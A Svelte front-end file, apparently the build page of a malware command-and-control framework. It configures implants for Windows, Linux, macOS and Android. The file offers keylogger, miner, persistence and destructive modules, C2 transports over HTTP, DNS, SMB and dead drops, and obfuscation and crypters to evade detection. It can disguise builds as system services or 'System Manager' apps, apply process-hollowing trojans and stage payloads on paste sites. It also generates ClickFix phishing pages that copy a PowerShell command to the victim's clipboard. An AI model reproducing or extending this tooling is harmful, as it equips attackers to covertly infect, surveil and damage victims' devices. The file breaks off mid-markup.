<script>
  import { onMount, onDestroy } from 'svelte'
  import { lastBuild, authToken, activeCampaign } from '../lib/stores.js'
  import { formatBytes } from '../lib/utils.js'
  import { api } from '../lib/api.js'

  // ── Sidebar resize ──────────────────────────────────────────────────
  let sidebarWidth = parseInt(localStorage.getItem('grvkt_build_sw') || '300')
  let resizing = false
  let resizeStartX = 0
  let resizeStartW = 0

  function startResize(e) {
    resizing = true
    resizeStartX = e.clientX
    resizeStartW = sidebarWidth
    document.body.style.cursor = 'col-resize'
    document.body.style.userSelect = 'none'
    window.addEventListener('mousemove', onResizeMove)
    window.addEventListener('mouseup', stopResize)
  }
  function onResizeMove(e) {
    if (!resizing) return
    const dx = e.clientX - resizeStartX
    sidebarWidth = Math.max(200, Math.min(520, resizeStartW + dx))
  }
  function stopResize() {
    resizing = false
    document.body.style.cursor = ''
    document.body.style.userSelect = ''
    localStorage.setItem('grvkt_build_sw', sidebarWidth)
    window.removeEventListener('mousemove', onResizeMove)
    window.removeEventListener('mouseup', stopResize)
  }
  onDestroy(() => {
    window.removeEventListener('mousemove', onResizeMove)
    window.removeEventListener('mouseup', stopResize)
  })

  const CAT_ORDER = ['COLLECTION','EXECUTION','PERSISTENCE','REMOTE_ACCESS','NETWORK','UTILITY','DESTRUCTIVE']
  const CAT_COLOR = {
    COLLECTION:    '#60a5fa',
    EXECUTION:     '#f59e0b',
    PERSISTENCE:   '#a78bfa',
    REMOTE_ACCESS: '#34d399',
    NETWORK:       '#22d3ee',
    UTILITY:       '#9ca3af',
    DESTRUCTIVE:   '#ef4444',
  }

  let modules = { capabilities: [], entry_points: [], output_formats: [] }
  let loading   = true
  let statusText = 'LOADING'
  let statusOk   = false
  let modState   = {}
  let catFilter  = 'ALL'
  let modSearch  = ''

  let cfg = {
    name: 'implant',
    c2_transport: 'http',
    c2_host: '',
    c2_port: 4443,
    c2_exfil_port: 4443,
    http_port: 8443,
    fallback_transports: [],
    dns_domain: '', dns_server: '',
    ws_port: 8765,
    smb_host: '', smb_pipe: 'grvt',
    deaddrop_url: '', deaddrop_key: '',
    sleep_interval: 500, jitter_percent: 0,
    kill_date: '',
    sms_cmd_whitelist: [],
    target_os: 'windows', target_arch: 'x64',
    output_format: 'exe', entry_point: 'main',
    hidden: true, static_link: false, request_admin: false,
    android_package: 'com.android.system.manager', android_app_label: 'System Manager',
    android_notif_title: 'System Service', android_notif_text: 'Running',
    android_ndk: false, android_anti_debug: true, android_dex_encrypt: false, android_dex_staged: false, android_dex_stage_url: '',
    android_cover: '', android_trojan_bind: false, android_trojan_apk_id: '',
    android_perm_strategy: 'aggressive',
    android_accessibility: false,
    macos_bundle_id: 'syncservicesd', macos_app_name: 'Sync Services',
    macos_bundle_version: '1.0', macos_persistence: 'launchagent_user',
    macos_keylogger_prompt: false, macos_process_preset: '',
    android_string_encryption: false, android_junk_code: false,
    android_control_flow: false, android_r8: false, android_resource_obf: false,
    ollvm: false, cfg_flatten: true, bogus_cf: true, substitution: true, string_obf: true,
    vm_protect: false, api_hashing: false,
    pe_crypter: false, pe_crypter_hidden: true, pe_crypter_sleep_check: true,
    pe_crypter_loader_sleep_obf: false, pe_crypter_loader_legit_calls: false,
    pe_crypter_sleep_ms: 3000,
    pe_crypter_staged: false,
    pe_crypter_loader_type: 'basic',
    pe_crypter_stager_profile: true, pe_crypter_stager_referer: true,
    pe_crypter_stager_fallback: true, pe_crypter_stager_alt_url: '',
    disguise_enabled: false,
    dg_company: '', dg_description: '', dg_product_name: '', dg_internal_name: '',
    dg_original_filename: '', dg_file_version: '', dg_product_version: '',
    dg_copyright: '', dg_manifest: false, dg_uac_level: 'asInvoker',
    dg_icon_id: '', dg_signature_donor: '', dg_pad_size_mb: 0,
    offline_buffer: false,
    offline_buffer_max_mb: 50,
  }

  // fallback transport add form state
  let fbAdding = false
  let fbNew = { type: 'http', host: '', port: 4443, http_port: 8443, dns_domain: '', dns_server: '', smb_host: '', smb_pipe: 'grvt', dd_url: '', dd_key: '' }
  function fbResetNew(type) {
    fbNew = { type, host: '', port: 4443, http_port: 8443, dns_domain: '', dns_server: '', smb_host: '', smb_pipe: 'grvt', dd_url: '', dd_key: '' }
  }
  function fbLabel(fb) {
    if (fb.type === 'dns')      return `dns → ${fb.dns_domain || '(no domain)'}`
    if (fb.type === 'smb')      return `smb → ${fb.smb_host || '.'}\\${fb.smb_pipe || 'grvt'}`
    if (fb.type === 'deaddrop') return `deaddrop → ${fb.dd_url || '(no url)'}`
    if (fb.type === 'http')     return `http → ${fb.host || '?'}:${fb.http_port || 8443}`
    if (fb.type === 'ws')       return `ws → ${fb.host || '?'}:${fb.http_port || 8765}`
    if (fb.type === 'icmp')     return `icmp → ${fb.host || '?'}`
    return `${fb.type} → ${fb.host || '?'}:${fb.port || 0}`
  }
  function fbAdd() {
    const fb = { ...fbNew }
    cfg.fallback_transports = [...cfg.fallback_transports, fb]
    fbAdding = false
    fbResetNew('http')
  }

  let iconUploading = false;  let iconUploadMsg = ''
  let donorUploading = false; let donorUploadMsg = ''

  let trojanTechnique = ''
  let trojanUploading = false; let trojanUploadMsg = ''
  let trojanExeId = ''
  let trojanSacrificial = 'RuntimeBroker'
  let trojanSelfDelete = true

  let apkDonorUploading = false; let apkDonorUploadMsg = ''

  let offlineMode = false

  let p2pMode = 'none'           // 'none' | 'parent' | 'child'
  let p2pListenPort = 9000
  let p2pParentHost = ''
  let p2pParentPort = 9000
  let p2pParentSessionId = ''
  let p2pPeerKey = ''            // hex; blank = auto-generated on build
  let p2pSessions = []           // fetched when child mode selected

  async function fetchP2pSessions() {
    try {
      const r = await api('/api/sessions')
      if (r.ok) {
        const d = await r.json()
        p2pSessions = (d.sessions || []).filter(s => s.active)
      }
    } catch {}
  }

  let logLines   = []
  let building   = false
  let buildId    = null
  let binaryName = null
  let binarySize = null
  let stagedPayloadUrl = null
  let stagedToken = null
  let detVerdict = null
  let detOverride = null
  let dlInProgress = false
  let buildCodesigned = false

  let restrictions = { admin: true, forced_transport: null, forced_host: null, forced_port: null, hidden_fields: [], permissions: null, quotas: null }
  let serverDomain = ''
  let ollvmAvail = null
  let covirtAvail = null

  // Draft & presets
  let draftPrompt = false
  let _savedDraft = null
  let presets = []
  let presetSaveOpen = false
  let presetLoadOpen = false
  let presetSaveName = ''
  let presetSaving = false

  $: if (!loading) {
    try { localStorage.setItem('grevikt_build_draft', JSON.stringify({ cfg: { ...cfg }, modState })) } catch {}
  }
  $: isFieldHidden = (name) => restrictions.hidden_fields.includes(name)
  $: perms = restrictions.permissions || {}
  $: quotas = restrictions.quotas
  $: permModules = perms.modules || {}
  $: blockedMods = permModules.blocked || []
  $: allowedMods = permModules.allowed || []
  $: forcedModules = perms.forced_modules || []
  $: forcedModNames = forcedModules.map(f => f.name)
  $: forcedObf = perms.forced_obfuscation || {}
  $: allowedTransports = perms.allowed_transports || []
  $: allowedTargetOs = (perms.allowed_targets || {}).os || []
  $: allowedTargetArch = (perms.allowed_targets || {}).arch || []
  $: osxcrossAvail = restrictions.osxcross_available || {}

  function isModBlocked(name) {
    if (blockedMods.includes(name)) return true
    if (allowedMods.length && !allowedMods.includes(name)) return true
    return false
  }

  $: if (offlineMode && cfg.target_os === 'android') offlineMode = false
  $: filteredCaps = modules.capabilities.filter(m => {
    if (offlineMode && m.name !== 'miner') return false
    if (!m.platforms?.includes(cfg.target_os)) return false
    if (m.admin_only && !restrictions.admin) return false
    if (catFilter !== 'ALL' && m.category !== catFilter) return false
    if (modSearch) {
      const q = modSearch.toLowerCase()
      if (!m.name.includes(q) && !m.description.toLowerCase().includes(q)) return false
    }
    return true
  })

  $: groupedCaps = (() => {
    const groups = {}
    for (const cat of CAT_ORDER) {
      const items = filteredCaps.filter(m => m.category === cat)
      if (items.length) groups[cat] = items
    }
    return groups
  })()

  $: enabledCount = Object.values(modState).filter(s => s.enabled).length
  $: if (cfg.target_os === 'android' && modState['keylogger']?.enabled) cfg.android_accessibility = true
  $: if (cfg.target_os) catFilter = 'ALL'
  $: if (cfg.target_os === 'android' && !['http', 'tcp', 'ws'].includes(cfg.c2_transport)) cfg.c2_transport = 'tcp'
  $: if (cfg.target_os === 'windows') { cfg.output_format = 'exe'; cfg.entry_point = 'main' }
     else if (cfg.target_os === 'linux') { cfg.output_format = 'elf'; cfg.entry_point = 'main'; cfg.api_hashing = false; cfg.pe_crypter = false; cfg.ollvm = false; cfg.vm_protect = false; cfg.disguise_enabled = false; trojanTechnique = '' }
     else if (cfg.target_os === 'android') { cfg.api_hashing = false; cfg.pe_crypter = false; cfg.ollvm = false; cfg.vm_protect = false; cfg.disguise_enabled = false; trojanTechnique = '' }
     else if (cfg.target_os === 'macos') { cfg.output_format = 'macho'; cfg.entry_point = 'main'; cfg.api_hashing = false; cfg.pe_crypter = false; cfg.ollvm = false; cfg.vm_protect = false; cfg.disguise_enabled = false; trojanTechnique = ''; if (!['x64','arm64','universal'].includes(cfg.target_arch)) cfg.target_arch = 'x64' }

  let stageBuildId = null
  let stageMethod = 'paste.rs'
  let stageGateUrl = (() => { try { return sessionStorage.getItem('grvkt_gate_url') || '' } catch { return '' } })()
  let stageGateToken = (() => { try { return sessionStorage.getItem('grvkt_gate_tok') || '' } catch { return '' } })()
  let stageGithubToken = (() => { try { return sessionStorage.getItem('grvkt_gh_pat') || '' } catch { return '' } })()
  let litterboxTime = '24h'
  let staging = false
  let stageResult = null
  let stageLoaderTab = 'powershell'
  let stageCopied = {}
  let stageSplit = false
  let stageSplitTab = 'ps_oneliner'
  let stageSplitCopied = {}

  $: try { if (stageGithubToken) sessionStorage.setItem('grvkt_gh_pat', stageGithubToken) } catch {}
  $: try { if (stageGateUrl) sessionStorage.setItem('grvkt_gate_url', stageGateUrl) } catch {}
  $: try { if (stageGateToken) sessionStorage.setItem('grvkt_gate_tok', stageGateToken) } catch {}

  function openStagePanel(bid) {
    stageBuildId = bid
    stageResult = null
    stageCopied = {}
    stageSplitCopied = {}
  }

  async function doStage() {
    if (!stageBuildId) return
    staging = true; stageResult = null; stageCopied = {}; stageSplitCopied = {}
    try {
      const body = {
        build_id: stageBuildId,
        host_method: stageMethod,
        github_token: stageGithubToken,
        gate_url: stageGateUrl || '',
        gate_token: stageGateToken || '',
        split: stageSplit,
        litterbox_time: litterboxTime,
      }
      const res = await api('/api/stage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body),
      })
      stageResult = await res.json()
    } catch (e) {
      stageResult = { status: 'error', error: e.message }
    }
    staging = false
  }

  function copyLoader(key) {
    if (!stageResult?.loaders?.[key]) return
    navigator.clipboard.writeText(stageResult.loaders[key])
    stageCopied = { ...stageCopied, [key]: true }
    setTimeout(() => { stageCopied = { ...stageCopied, [key]: false } }, 2000)
  }

  function copySplitField(key) {
    if (!stageResult?.[key]) return
    navigator.clipboard.writeText(stageResult[key])
    stageSplitCopied = { ...stageSplitCopied, [key]: true }
    setTimeout(() => { stageSplitCopied = { ...stageSplitCopied, [key]: false } }, 2000)
  }

  function copySplitUrl(idx) {
    const url = stageResult?.split_urls?.[idx]
    if (!url) return
    navigator.clipboard.writeText(url)
    stageSplitCopied = { ...stageSplitCopied, [`url_${idx}`]: true }
    setTimeout(() => { stageSplitCopied = { ...stageSplitCopied, [`url_${idx}`]: false } }, 2000)
  }

  let compilingLoader = false
  async function downloadCompiledLoader() {
    if (!stageResult?.url || !stageResult?.xor_key) return
    compilingLoader = true
    try {
      const res = await fetch('/api/stage/compile-loader', {
        method: 'POST',
        credentials: 'include',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: stageResult.url, xor_key_hex: stageResult.xor_key }),
      })
      if (!res.ok) {
        const t = await res.text()
        alert('Compile failed: ' + t)
        return
      }
      const blob = await res.blob()
      const a = document.createElement('a')
      a.href = URL.createObjectURL(blob)
      a.download = 'loader.exe'
      a.click()
    } catch (e) {
      alert('Error: ' + e.message)
    } finally {
      compilingLoader = false
    }
  }

  const MACOS_PRESETS = {
    '':             null,
    'cfprefsd':     { app_name: 'cfprefsd',      bundle_id: 'cfprefsd' },
    'nsurlsessiond':{ app_name: 'nsurlsessiond', bundle_id: 'nsurlsessiond' },
    'trustd':       { app_name: 'trustd',         bundle_id: 'trustd' },
    'configd':      { app_name: 'configd',         bundle_id: 'configd' },
    'useractivityd':{ app_name: 'useractivityd',  bundle_id: 'useractivityd' },
    'syncservicesd':{ app_name: 'syncservicesd',  bundle_id: 'syncservicesd' },
    'parsecd':      { app_name: 'parsecd',         bundle_id: 'parsecd' },
  }
  function applyMacosPreset(key) {
    cfg.macos_process_preset = key
    const p = MACOS_PRESETS[key]
    if (p) { cfg.macos_app_name = p.app_name; cfg.macos_bundle_id = p.bundle_id }
  }

  let allBuilds = []
  let buildsLoading = false
  let expandedBuildId = null

  // ClickFix lure: a build can carry a page whose button copies a PowerShell
  // line to the clipboard. The command runs outside the browser, so it needs
  // an absolute base URL for this server.
  let clickfixBuildId = null
  let clickfixBase = ''
  let clickfixMode = 'win_r'
  let clickfixBusy = false
  let clickfixError = ''
  let clickfixUrl = ''

  // Let the server fill the fallback transports from the gate plan.
  let autoFallback = false

  function toggleAutoFallback() {
    autoFallback = !autoFallback
    if (autoFallback) cfg.fallback_transports = []
  }

  async function makeClickfix(buildId) {
    clickfixBusy = true
    clickfixError = ''
    try {
      const res = await api('/api/phish/clickfix', {
        method: 'POST',
        body: {
          build_id: buildId,
          base_url: clickfixBase || window.location.origin,
          mode: clickfixMode,
        },
      })
      const data = await res.json()
      if (!res.ok) throw new Error(data.detail || data.error || 'Failed')
      // A popup without a real click is blocked, so show a link instead.
      // The server serves the page at /dl/<token>/clickfix.
      clickfixUrl = (clickfixBase || window.location.origin).replace(/\/+$/, '') + data.clickfix_url
    } catch (e) {
      clickfixError = e.message || String(e)
    }
    clickfixBusy = false
  }

  async function loadBuilds() {
    buildsLoading = true
    try {
      const campId = $activeCampaign?.id
      const url = campId ? `/api/builds?campaign_id=${encodeURIComponent(campId)}` : '/api/builds'
      const r = await api(url)
      if (r.ok) {
        const d = await r.json()
        allBuilds = d.builds || []
      }
    } catch(e) {
      console.error('loadBuilds failed:', e)
    } finally {
      buildsLoading = false
    }
  }

  $: $activeCampaign, loadBuilds()

  async function deleteBuild(buildId) {
    if (!confirm(`Delete build ${buildId}?\nThis revokes its token immediately — the implant will stop communicating.`)) return
    await api(`/api/builds/${buildId}`, { method: 'DELETE' })
    await loadBuilds()
  }

  function formatTs(ts) {
    if (!ts) return ''
    return new Date(ts * 1000).toLocaleString()
  }

  onMount(async () => {
    const lb = $lastBuild
    if (lb?.buildId && lb?.binaryName && !buildId) {
      const check = await api(`/api/download/${lb.buildId}/${lb.binaryName}`, { method: 'HEAD' }).catch(() => null)
      if (check && check.ok) {
        buildId = lb.buildId; binaryName = lb.binaryName; binarySize = lb.binarySize
      } else {
        lastBuild.set(null)
      }
    }
    loadBuilds()
    try {
      const rRes = await api('/api/build/restrictions')
      if (rRes.ok) {
        restrictions = await rRes.json()
        serverDomain = restrictions.default_host || ''
        if (restrictions.forced_transport) cfg.c2_transport = restrictions.forced_transport
        const defaultHost = restrictions.default_host || restrictions.forced_host
        if (defaultHost && !cfg.c2_host) cfg.c2_host = defaultHost
        if (restrictions.forced_port) cfg.http_port = restrictions.forced_port
      }
    } catch {}
    try { const r = await api('/api/ollvm/status'); if (r.ok) { const d = await r.json(); ollvmAvail = d.available } } catch {}
    try { const r = await api('/api/covirt/status'); if (r.ok) { const d = await r.json(); covirtAvail = d.available } } catch {}
    try {
      const res = await api('/api/modules')
      if (!res.ok) throw new Error(`HTTP ${res.status}`)
      const data = await res.json()
      modules = {
        capabilities: data.capabilities || [],
        entry_points: data.entry_points || ['main','dllmain','service'],
        output_formats: data.output_formats || ['exe','dll'],
      }
      for (const m of modules.capabilities) {
        if (!modState[m.name]) {
          const opts = {}
          for (const [k, v] of Object.entries(m.options || {})) {
            opts[k] = v.default !== undefined ? v.default : ''
          }
          modState[m.name] = { enabled: false, expanded: false, opts }
        }
      }
      const fm = restrictions.permissions?.forced_modules || []
      for (const f of fm) {
        if (modState[f.name]) {
          modState[f.name].enabled = true
          if (f.config) Object.assign(modState[f.name].opts, f.config)
        }
      }
      const fObf = restrictions.permissions?.forced_obfuscation || {}
      for (const [k, v] of Object.entries(fObf)) {
        if (k in cfg) cfg[k] = v
      }
      modState = { ...modState }
      statusText = 'READY'; statusOk = true
    } catch (e) {
      statusText = 'ERROR'; statusOk = false
      addLog('!', `Failed to load modules: ${e.message}`)
    }
    loading = false
    try {
      const raw = localStorage.getItem('grevikt_build_draft')
      if (raw) { _savedDraft = JSON.parse(raw); draftPrompt = true }
    } catch {}
    loadPresets()
  })

  function addLog(prefix, text) { logLines = [...logLines, { prefix, text }] }
  function toggleModule(name) {
    if (!restrictions.admin && (forcedModNames.includes(name) || isModBlocked(name))) return
    modState[name] = { ...modState[name], enabled: !modState[name].enabled }
    modState = { ...modState }
  }
  function toggleExpand(name, e) {
    e.stopPropagation()
    modState[name] = { ...modState[name], expanded: !modState[name].expanded }
    modState = { ...modState }
  }
  function hasOptions(m) { return m.options && Object.keys(m.options).length > 0 }
  function setOptValue(modName, optKey, value) {
    modState[modName].opts[optKey] = value
    modState = { ...modState }
  }
  function toggleMultiselect(modName, optKey, choice) {
    const cur = modState[modName].opts[optKey] || []
    const arr = Array.isArray(cur) ? cur : []
    const idx = arr.indexOf(choice)
    modState[modName].opts[optKey] = idx >= 0 ? arr.filter(x => x !== choice) : [...arr, choice]
    modState = { ...modState }
  }

  function restoreDraft() {
    if (!_savedDraft) return
    if (_savedDraft.cfg) cfg = { ...cfg, ..._savedDraft.cfg }
    // re-apply forced obfuscation values so a draft can't override admin settings
    const fObf = restrictions.permissions?.forced_obfuscation || {}
    for (const [k, v] of Object.entries(fObf)) { if (k in cfg) cfg[k] = v }
    if (_savedDraft.modState) {
      for (const [k, v] of Object.entries(_savedDraft.modState)) {
        if (modState[k]) modState[k] = { ...modState[k], ...v }
      }
      modState = { ...modState }
    }
    draftPrompt = false; _savedDraft = null
  }
  function discardDraft() {
    try { localStorage.removeItem('grevikt_build_draft') } catch {}
    draftPrompt = false; _savedDraft = null
  }

  async function loadPresets() {
    try {
      const r = await api('/api/builds/presets')
      if (r.ok) presets = await r.json()
    } catch {}
  }
  async function savePreset() {
    if (!presetSaveName.trim()) return
    presetSaving = true
    try {
      const r = await api('/api/builds/presets', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name: presetSaveName.trim(), config_json: { cfg: { ...cfg }, modState } })
      })
      if (r.ok) { presetSaveName = ''; presetSaveOpen = false; await loadPresets() }
    } catch {} finally { presetSaving = false }
  }
  function applyPreset(preset) {
    try {
      const data = JSON.parse(preset.config_json)
      if (data.cfg) cfg = { ...cfg, ...data.cfg }
      if (data.modState) {
        for (const [k, v] of Object.entries(data.modState)) {
          if (modState[k]) modState[k] = { ...modState[k], ...v }
        }
        modState = { ...modState }
      }
      presetLoadOpen = false
    } catch {}
  }
  async function deletePreset(id) {
    try {
      await api(`/api/builds/presets/${id}`, { method: 'DELETE' })
      presets = presets.filter(p => p.id !== id)
    } catch {}
  }

  async function requestOverride() {
    if (!stagedToken) return
    const reason = prompt('Reason for overriding the detection gate:')
    if (!reason) return
    try {
      const res = await api('/api/detgate/override', { method: 'POST', body: { key: stagedToken, reason } })
      if (!res.ok) throw new Error(`HTTP ${res.status}`)
      detOverride = reason
      addLog('*', `Gate override recorded: ${reason}`)
    } catch (e) {
      addLog('!', `Override failed: ${e.message || e}`)
    }
  }

  async function doBuild() {

    building = true; buildId = null; binaryName = null; binarySize = null; stagedPayloadUrl = null; stageBuildId = null; stageResult = null; buildCodesigned = false
    stagedToken = null; detVerdict = null; detOverride = null
    logLines = []
    addLog('*', `Building ${cfg.name} → ${cfg.target_os}${cfg.target_os === 'android' ? ' (APK)' : '/'+cfg.target_arch+' '+cfg.output_format}`+(cfg.target_os === 'macos' && cfg.target_arch === 'universal' ? ' (fat binary)' : ''))

    const capabilities = []
    for (const m of modules.capabilities) {
      const st = modState[m.name]
      if (!st?.enabled) continue
      const cap = { name: m.name }
      for (const [k, v] of Object.entries(st.opts || {})) cap[k] = v
      capabilities.push(cap)
      addLog('+', `  ${m.name}`)
    }
    const payload = {
      name: cfg.name,
      transport: cfg.c2_transport,
      fallback_transports: cfg.fallback_transports.filter(fb => fb.type !== cfg.c2_transport),
      auto_fallback: autoFallback,
      failover_limit: 3,
      http_port: Number(cfg.http_port) || 443,
      c2_host: cfg.c2_host,
      c2_port: Number(cfg.c2_port),
      c2_exfil_port: Number(cfg.c2_exfil_port),
      dns_domain: cfg.dns_domain || '',
      dns_server: cfg.dns_server || '',
      ws_port: Number(cfg.ws_port) || 8765,
      smb_host: cfg.smb_host || '',
      smb_pipe: cfg.smb_pipe || 'grvt',
      deaddrop_url: cfg.deaddrop_url || '',
      deaddrop_key: cfg.deaddrop_key || '',
      sleep_interval: Number(cfg.sleep_interval),
      jitter_percent: Number(cfg.jitter_percent),
      kill_date: cfg.kill_date || '',
      offline_buffer: { enabled: cfg.offline_buffer, max_mb: Number(cfg.offline_buffer_max_mb) || 50 },
      offline_mode: offlineMode,
      sms_cmd_whitelist: (cfg.sms_cmd_whitelist || []).filter(n => n),
      target: { os: cfg.target_os, arch: cfg.target_arch },
      capabilities,
      obfuscation: {
        ollvm: cfg.ollvm, cfg_flatten: cfg.cfg_flatten, bogus_cf: cfg.bogus_cf,
        substitution: cfg.substitution, string_obf: cfg.string_obf,
        vm_protect: cfg.vm_protect, api_hashing: cfg.api_hashing,
        pe_crypter: cfg.pe_crypter,
        pe_crypter_opts: { hidden: cfg.pe_crypter_hidden, sleep_check: cfg.pe_crypter_sleep_check, loader_sleep_obf: cfg.pe_crypter_loader_sleep_obf, loader_legit_calls: cfg.pe_crypter_loader_legit_calls, sleep_ms: cfg.pe_crypter_loader_sleep_obf ? (cfg.pe_crypter_sleep_ms || 0) : 0, staged: cfg.pe_crypter_staged, loader_type: cfg.pe_crypter_loader_type || 'basic', stager_profile: cfg.pe_crypter_stager_profile, stager_referer: cfg.pe_crypter_stager_referer, stager_fallback: cfg.pe_crypter_stager_fallback, stager_alt_url: cfg.pe_crypter_stager_alt_url || '' },
        string_encryption: cfg.android_string_encryption,
        junk_code: cfg.android_junk_code,
        control_flow: cfg.android_control_flow,
        r8: cfg.android_r8,
        resource_obf: cfg.android_resource_obf,
      },
      execution: {
        entry_point: cfg.entry_point, output_format: cfg.output_format,
        hidden: cfg.hidden, static_link: cfg.static_link,
        request_admin: cfg.request_admin, persistence: false,
      },
    }

    if (cfg.target_os === 'android') {
      payload.android = {
        package: cfg.android_package || 'com.android.system.manager',
        app_label: cfg.android_app_label || 'System Manager',
        notif_title: cfg.android_notif_title || 'System Service',
        notif_text: cfg.android_notif_text || 'Running',
        ndk: cfg.android_ndk,
        anti_debug: cfg.android_anti_debug,
        dex_encrypt: cfg.android_dex_encrypt,
        dex_staged: cfg.android_dex_staged,
        dex_stage_url: cfg.android_dex_stage_url || '',
        cover_template: cfg.android_cover || '',
        trojan_bind: cfg.android_trojan_bind,
        trojan_apk_id: cfg.android_trojan_apk_id || '',
        perm_strategy: cfg.android_perm_strategy || 'aggressive',
        accessibility: cfg.android_accessibility,
      }
    }

    if (cfg.target_os === 'macos') {
      payload.macos = {
        bundle_id:       cfg.macos_bundle_id || 'syncservicesd',
        app_name:        cfg.macos_app_name || 'Sync Services',
        bundle_version:  cfg.macos_bundle_version || '1.0',
        persistence:     cfg.macos_persistence || 'launchagent_user',
        keylogger_prompt: cfg.macos_keylogger_prompt,
        process_preset:  cfg.macos_process_preset || '',
      }
    }

    if (cfg.disguise_enabled && cfg.target_os !== 'android') {
      payload.disguise = {
        version_info: {
          company: cfg.dg_company, description: cfg.dg_description,
          product_name: cfg.dg_product_name, internal_name: cfg.dg_internal_name,
          original_filename: cfg.dg_original_filename, file_version: cfg.dg_file_version,
          product_version: cfg.dg_product_version, copyright: cfg.dg_copyright,
        },
        manifest: cfg.dg_manifest, uac_level: cfg.dg_uac_level,
        icon_id: cfg.dg_icon_id,
        signature_donor: cfg.dg_signature_donor,
        pad_size_mb: cfg.dg_pad_size_mb || 0,
      }
    }

    if (trojanTechnique === 'hollowing' && trojanExeId) {
      payload.trojan = { technique: 'hollowing', legit_exe_id: trojanExeId, sacrificial_process: trojanSacrificial, self_delete: trojanSelfDelete }
      payload.target.os = 'windows'
    }

    if (p2pMode === 'parent') {
      payload.p2p = { listen_port: Number(p2pListenPort) || 9000, peer_key: p2pPeerKey }
    } else if (p2pMode === 'child') {
      payload.p2p = {
        parent_host: p2pParentHost,
        parent_port: Number(p2pParentPort) || 9000,
        parent_session_id: p2pParentSessionId,
        peer_key: p2pPeerKey,
      }
    }

    try {
      const res  = await api('/api/build', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) })
      const data = await res.json().catch(() => ({}))
      if (!res.ok) {
        const errMsg = data.error || data.detail || `Build failed (HTTP ${res.status})`
        addLog('!', errMsg)
        for (const e of data.errors || []) {
          for (const line of String(e).split('\n').slice(0, 20)) {
            if (line.trim()) addLog('!', line)
          }
        }
        return
      }
      if (data.status === 'success') {
        buildId = data.build_id
        const parts = data.binary ? data.binary.split('/') : []
        binaryName = parts[parts.length - 1] || cfg.name
        binarySize = data.binary_size
        stagedPayloadUrl = data.staged_payload_url || null
        stagedToken = data.staged_payload_token || null
        detVerdict = data.detgate || null
        buildCodesigned = !!data.codesigned
        addLog('+', `SUCCESS: ${buildId}`)
        addLog('+', `Binary: ${binaryName}  (${formatBytes(binarySize)})`)
        if (buildCodesigned) addLog('+', `Authenticode signed`)
        if (stagedPayloadUrl) addLog('+', `Payload URL: ${stagedPayloadUrl}`)
        if (stagedToken) addLog('*', `Stage token: ${stagedToken}  (sha256 ${(data.staged_payload_sha256 || '').slice(0, 16)})`)
        if (detVerdict) {
          const lv = String(detVerdict.level || '').toUpperCase()
          addLog(detVerdict.level === 'clean' ? '+' : '!', `Detection gate: ${detVerdict.score}/100 ${lv} (review at ${detVerdict.review_at}, block at ${detVerdict.block_at})`)
          for (const f of (detVerdict.findings || []).slice(0, 6)) addLog('*', `  +${f.points} ${f.finding}`)
        }
        if (data.staged_payload_blocked) addLog('!', 'Stage is blocked by the detection gate until an override is recorded')
        lastBuild.set({ buildId, binaryName, binarySize })
        stageBuildId = buildId
        loadBuilds()
      } else {
        addLog('!', `FAILED: ${data.error || data.status || 'unknown error'}`)
        for (const e of data.errors || []) {
          for (const line of String(e).split('\n').slice(0, 20)) {
            if (line.trim()) addLog('!', line)
          }
        }
      }
    } catch (e) { addLog('!', `Request failed: ${e.message || e.error || 'Unknown error'}`) }
    finally { building = false }
  }

  async function dlBuild(bid, fname) {
    if (dlInProgress) return
    dlInProgress = true
    try {
      const res = await api(`/api/download/${bid}/${fname}`)
      if (!res.ok) { alert('Download failed'); return }
      const blob = await res.blob()
      const url = URL.createObjectURL(blob)
      const a = document.createElement('a')
      a.href = url; a.download = fname
      document.body.appendChild(a); a.click(); document.body.removeChild(a)
      URL.revokeObjectURL(url)
    } catch (e) {
      alert('Download failed: ' + (e.message || e))
    } finally {
      dlInProgress = false
    }
  }


</script>

<div class="build-layout">

  
  <aside class="caps-panel" style="width:{sidebarWidth}px">
    <div class="panel-head">
      <span class="panel-title">CAPABILITIES</span>
      {#if enabledCount > 0}
        <span class="badge">{enabledCount}</span>
      {/if}
    </div>

    <div class="caps-filters">
      <input class="mod-search" type="text" bind:value={modSearch} placeholder="search modules…" />
      <div class="cat-btns">
        <button class="cat-btn" class:active={catFilter==='ALL'} on:click={() => catFilter='ALL'}>ALL</button>
        {#each CAT_ORDER as cat}
          {@const hasAny = modules.capabilities.some(m => {
            return m.category === cat && m.platforms?.includes(cfg.target_os)
          })}
          {#if hasAny}
            <button class="cat-btn" class:active={catFilter===cat}
              on:click={() => catFilter = cat}>{cat}</button>
          {/if}
        {/each}
      </div>
    </div>

    <div class="mod-list">
      {#if loading}
        <div class="empty-msg padded">Loading modules…</div>
      {:else if filteredCaps.length === 0}
        <div class="empty-msg padded">No modules match.</div>
      {:else}
        {#each Object.entries(groupedCaps) as [cat, mods]}
          {@const catClr = CAT_COLOR[cat] || '#9ca3af'}
          <div class="cat-group">
            <div class="cat-header" style="color:{catClr};border-left-color:{catClr}">{cat}</div>
            {#each mods as m}
              {@const st = modState[m.name] || { enabled: false, expanded: false, opts: {} }}
              {@const forced = !restrictions.admin && forcedModNames.includes(m.name)}
              {@const blocked = !restrictions.admin && isModBlocked(m.name)}
              <div class="mod-card" class:enabled={st.enabled} class:forced class:blocked
                style={st.enabled ? `border-left-color:${catClr};background:${catClr}0d` : ''}
                on:click={() => toggleModule(m.name)} role="button" tabindex="0"
                on:keypress={e => e.key==='Enter' && toggleModule(m.name)}>
                <div class="mod-row">
                  <span class="mod-check">{forced ? '◆' : blocked ? '✕' : st.enabled ? '■' : '□'}</span>
                  <div class="mod-info">
                    <span class="mod-name">
                      {m.name}
                      {#if forced}<span class="perm-badge perm-forced">FORCED</span>{/if}
                      {#if blocked}<span class="perm-badge perm-blocked">BLOCKED</span>{/if}
                      {#if m.platforms}
                        {#if m.platforms.length >= 3}
                          <span class="plat-badge plat-both">ALL</span>
                        {:else if m.platforms.length === 2 && m.platforms.includes('windows') && m.platforms.includes('linux')}
                          <span class="plat-badge plat-both">WIN+LNX</span>
                        {:else if m.platforms.includes('android') && m.platforms.length === 1}
                          <span class="plat-badge plat-android">APK</span>
                        {:else if m.platforms.includes('windows')}
                          <span class="plat-badge plat-win">WIN</span>
                        {:else if m.platforms.includes('linux')}
